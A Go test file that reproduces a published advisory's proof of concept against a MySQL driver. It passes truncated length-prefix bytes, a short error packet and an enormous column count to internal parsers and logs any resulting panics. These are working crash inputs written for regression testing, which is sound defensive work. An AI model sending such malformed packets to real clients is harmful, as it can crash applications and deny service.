package mysql

// Progression copy of the PoC posted in GHSA-4q4x-c282-5w2r (public text of our own report).
// Builds against v1.10.1: uses only readLengthEncodedInteger, handleErrorPacket, readColumns.
// Case labels deliberately contain no hex tokens so the fz.py scrub keeps the PANIC lines.
// Pass/fail is not the signal: the tests always pass; the signal is a PANIC line in the log.

import "testing"

func try(t *testing.T, name string, f func()) {
	t.Helper()
	defer func() {
		if r := recover(); r != nil {
			t.Logf("PANIC %s: %v", name, r)
		} else {
			t.Logf("ok %s: no panic", name)
		}
	}()
	f()
}

func TestAdvisoryRepro(t *testing.T) {
	try(t, "readLengthEncodedInteger-2byte-prefix", func() { readLengthEncodedInteger([]byte{0xfc}) })
	try(t, "readLengthEncodedInteger-3byte-prefix", func() { readLengthEncodedInteger([]byte{0xfd, 1}) })
	try(t, "readLengthEncodedInteger-8byte-prefix", func() { readLengthEncodedInteger([]byte{0xfe, 1, 2}) })
	mc := &mysqlConn{}
	try(t, "handleErrorPacket-short", func() { mc.handleErrorPacket([]byte{0xff}) })
}

func TestAdvisoryColumnCount(t *testing.T) {
	mc := &mysqlConn{}
	num, _, _ := readLengthEncodedInteger([]byte{0xfe, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0x7f})
	try(t, "readColumns-huge-count", func() { mc.readColumns(int(num), nil) })
}
